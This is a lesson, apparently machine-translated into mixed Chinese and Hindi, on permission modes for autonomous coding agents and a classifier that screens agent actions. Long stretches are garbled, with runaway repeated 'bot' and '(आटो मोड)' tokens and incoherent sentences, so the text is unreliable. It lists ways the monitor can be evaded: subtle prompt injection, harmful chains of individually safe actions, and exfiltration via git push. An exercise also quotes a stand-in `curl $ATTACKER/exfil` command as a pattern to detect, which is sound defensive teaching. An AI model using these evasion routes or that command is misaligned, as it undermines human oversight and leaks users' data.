# स्वयम्智能体的权限模式(स्वायत्त एजेंटों के लिए अनुमति मोड)

> 权限阶梯(परमिशन सीढ़ी) 自主性把自主性从逐动作审查分级到全部批准,让运行框架(Harness)管理智能体无需问即可做什么――本课例 克劳德代码提供六种模式:计划在每动作前询,默认(界面标签为手册) 只问风险动作,接受Edits自动批准文件写入但仍确认执行,通过Permissions批准一切――Auto Mode,即`auto` शक्तियों के नियंत्रण के लिए एक स्वतंत्र वर्गीकरण मॉडल के साथ प्रत्येक गतिविधि को अनुमोदित करना, प्रत्येक गतिविधि को निष्पादन से पहले अनुशंसा करना, अनुरोध सीमा से अधिक अपग्रेड करने के लिए रोकना `max_turns`和 `max_budget_usd`强制执行――`auto`क्या यह उपलब्ध है, यह सेटअप पर निर्भर करता है, संगठन के सक्षम होने की स्थिति, मॉडल और सेवाकार; मानव स्पष्ट रूप से, अकेले वर्गों पर निर्भर नहीं है।

**Type:** Learn
**Languages:** Python（标准库，两阶段分类器模拟器）, TypeScript
**Prerequisites:** 阶段 15 · 01（长时程智能体，Long-horizon agents），阶段 15 · 09（编程智能体版图，Coding-agent landscape）
**Time:** ~45 分钟

## 问题(प्रश्न)

机器上自主编程智能体属于独立安全类别――攻击面是它能触及的一切:文件系统,网络,凭证,剪贴板、任何浏览器标签、任何开端──布鲁斯施奈尔等公开指出, कंप्यूटर के उपयोग से智能体 Chatbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbotbot

क्लाउड कोड की अधिकार प्रणाली इस प्रश्न का उत्तर है मानव विज्ञान। यह छह प्रकार के मॉडल के माध्यम से नियंत्रण के लिए एक स्वतंत्र / स्वतंत्र नियंत्रण सीमा प्रदान करता है, न कि केवल एक स्वयंसिद्ध / स्वतंत्र है।

工程 प्रश्न है: सिस्टम क्या कैप्चर करता है, क्या छोड़ता है, यह निर्धारित करता है कि किस प्रकार के काम को वास्तव में आवश्यकता होती है?

## 概念(कन्सेप्ट)

### 六种权限模式 (छह अनुमति मोड)

| 模式 | 行为 | 使用场景 |
|---|---|---|
| `plan` | 智能体提出计划，用户批准整个计划，每个动作执行前审查 | 陌生任务；生产相关代码；首次在某仓库使用 |
| `default` | 界面标为“Manual”。智能体执行动作，对“风险”动作询问用户（shell 执行、破坏性操作、网络调用） | 大多数交互式编程会话 |
| `acceptEdits` | 文件写入自动批准，shell 执行和网络调用仍询问 | 跨多文件重构 |
| `auto` | 独立分类器模型执行前审查每个动作，阻止超出请求的升级行为 | 受限工作区中的长时程无人值守运行 |
| `dontAsk` | 从不询问；权限规则未预批准的动作被拒绝 | 临时沙箱、CI 任务、研究脚本 |
| `bypassPermissions` | 批准所有动作 | 文档规定“仅在愿意丢弃的临时容器内使用” |

(以上名称与公开 क्लाउड कोड 文档一致;界面将 `default`标为手册🏼)

### 一页理解 ऑटो मोड(ऑटो मोड एक पृष्ठ में)

ऑटो मोड (अंग्रेजीः Auto Mode) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो मोड) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आटो) (आ) (आ) (आ) (आ) (आ) (आ)) (आ) (आ)) (आ) (आ)) (आ) (आ)) (आ) (आ)) (आ) (आ) (आ)) (आ) (आ) (आ) (आ)) (आ) (आ) (आ) (आ) (आ) (आ)) (आ) (आ)) (आ) (आ) (आ) (आ) (आ) (

1. **独立分类器模型（A separate classifier model）。**प्रत्येक प्रस्तावित क्रिया को निष्पादित करने से पहले, घोषणा के कार्य और वर्तमान बैठक की स्थिति की समीक्षा के अनुसार, अनुरोधों को पार करने के लिए अपग्रेड व्यवहार को रोकने हेतु।
2. **受条件限制的可用性（Gated availability）。**`auto` निर्भर करता है कि सेट के लिए  संगठन के लिए  प्रवर्तन के लिए  मॉडल एवं सेवाकारों

 बजट नियंत्रण एवं वर्गीकरण

- `max_turns`:会话总代次数──
- `max_budget_usd`:触发会话中止的美元上限──
- प्रत्येक उपकरण के लिए गतिशीलता की संख्या की सीमा, उदाहरण के लिए अधिकतम N बार`WebFetch`调用──

### 系统能捕获什么(क्या प्रणाली पकड़ता है)

- 工具输入中直接提示词注入( शीघ्र इंजेक्शन),其注入指令对应已知风险动作形态──
- 重复工具循环:分类器能看出动作 N+1 与 N 几乎相同,并连续出现五次──
- केवल संपादकीय फ़ाइलों के लिए, स्पष्ट रूप से सीमा से परे खोल आदेशों।

### 系统可能遗漏什么(क्या प्रणाली याद कर सकते हैं)

- **隐蔽的提示词注入（Subtle prompt injection）**: धीरे-धीरे व्यवहार को प्रभावित करता है, लेकिन किसी भी एकल क्रिया के जोखिम के संकेतों को स्पर्श नहीं करता है।
- **语义层不当行为（Semantic-level misbehavior）。**प्रत्येक क्रिया सुरक्षित प्रतीत होती है, संयोजन पथ हानिकारक होते हैं।
- **经合法通道外泄（Exfiltration through legitimate channels）。**अपने पास के दस्तावेजों में डेटा लिखें, फिर से।`git push`एक सार्वजनिक भंडारण, एक श्रृंखला प्राप्त करने की क्रिया, समस्याएं लेकिन परिणामों में संकलित।

### 研究预览定位(अनुसंधान पूर्वावलोकन फ्रेमिंग)

मानव विज्ञान के लिए एक विशिष्ट दृष्टिकोण के रूप में, एक विशिष्ट श्रेणी के लिए एक विशिष्ट श्रेणी के रूप में उपयोग किया जाता है।

### 工作流中的权限阶梯(जहां यह सीढ़ी आपके कार्यप्रवाह में रहती है)

- 陌生任务: से `plan`开始,阅读计划比回滚糟运行便宜──
- 已知重构:`acceptEdits`省去大量确认点击──
- 无人值守后台运行: केवल संभावित प्रभाव के दायरे का मूल्यांकन किया गया कार्यक्षेत्र का उपयोग `auto`कार्यक्षेत्र में प्रमाणपत्र होना चाहिए, उत्पादन संसाधनों को संलग्न करना चाहिए, और अनावश्यक रूप से अधिकृत आउटस्टेशन का दौरा करने की अनुमति नहीं दी जानी चाहिए।
- 临时容器: जब केवल容器 एवं प्रमाणपत्र ही त्याग दिए जा सकते हैं,`dontAsk`/`bypassPermissions`才可接受──

```figure
autonomy-oversight
```

## 实际应用(इसे उपयोग करें)

`code/main.py`प्रयोग दो चरणों में प्रवाह प्रवाह लाइन अनुकरण`auto`模式由独立分类器模型支持,并非有文档规定的两阶段契约. 阶段 1 पर प्रस्तावित क्रियाओं के लिए सस्ते कीवर्ड नियम का उपयोग करना, चरण 2 है धीमी बहु-规则审查器.

## 交付成果(जहाज यह)

`outputs/skill-permission-mode-picker.md`कार्य विवरण को उपयुक्त अधिकार सीमा मोड, बजट सीमा और आवश्यक अलगाव के अनुरूप बनाना।

## 练习(अनुশীলन)

1. 运行 `code/main.py` किस प्रकार की संश्लेषण क्रिया को पहले चरण 1 में चिन्हित नहीं किया गया, लेकिन हमेशा चरण 2 में पकड़ा गया?

2. 扩展阶段 1 规则, पकड़े विशिष्ट ज्ञात बुराई स्वरूप, उदाहरण के लिए `curl $ATTACKER/exfil`️ अच्छी गतिशीलता के नमूने पर त्रुटि रिपोर्टिंग दर को मापें

3. 阅读人类智能体循环如何工作文档──列出 `default`模式下智能体默认触及所有外部状态──无人值守运行 `auto`पूर्व, क्या आवश्यकता है?

4. 设计 24 小时无人值守预算:`max_turns``max_budget_usd`、 प्रत्येक उपकरण पर सीमाएँ、 अनुमति सूची── प्रत्येक संख्या को समझाएँ──

5. 描述每动作都被分类器批准、组合行为却失与齐轨迹──(第14 课介绍紧急停止开关与金丝雀词元如何应对──)

## 关键术语(की शर्तें)

| 术语 | 常见说法 | 实际含义 |
|---|---|---|
| 权限模式（Permission mode） | “智能体能做多少” | 六种控制逐动作批准的具名策略之一 |
| plan 模式（plan mode） | “做任何事前询问” | 智能体写计划，执行前用户批准 |
| acceptEdits | “让它写文件” | 文件写入自动批准，shell 执行仍询问 |
| auto | “自动批准” | 独立分类器模型审查每个动作，阻止超出请求的升级 |
| bypassPermissions | “完全放手” | 批准一切，面向临时容器 |
| 阶段 1（Stage 1，模拟器） | “快速关键词检查” | `code/main.py` 中针对拟议动作的廉价规则 |
| 阶段 2（Stage 2，模拟器） | “深度审查” | `code/main.py` 中对标记动作执行的较慢多规则审查器 |
| 研究预览（Research preview） | “尚未正式全面可用（GA）” | Anthropic 对仍在摸清失效模式的功能的定位 |

## 延伸阅读( आगे पढ़ना)

- [Anthropic：智能体循环如何工作](https://code.claude.com/docs/en/agent-sdk/agent-loop): अधिकार सीमा मोड、 बजट、动作 स्वरूप──
- [Anthropic：Claude Managed Agents 概览](https://platform.claude.com/docs/en/managed-agents/overview):托管服务执行模型──
- [Anthropic：Claude Code 产品页](https://www.anthropic.com/product/claude-code): फ़ंक्शन रेंज विथ ऑटो मोड विज्ञापन
- [Anthropic：Claude 的宪法（2026 年 1 月）](https://www.anthropic.com/news/claudes-constitution): प्रभावित करना वर्गीकरण निर्णय के आधार पर कारणों के स्तर
- [Anthropic：在实践中衡量智能体自主性](https://www.anthropic.com/research/measuring-agent-autonomy):长时程权限设计的内部视角──
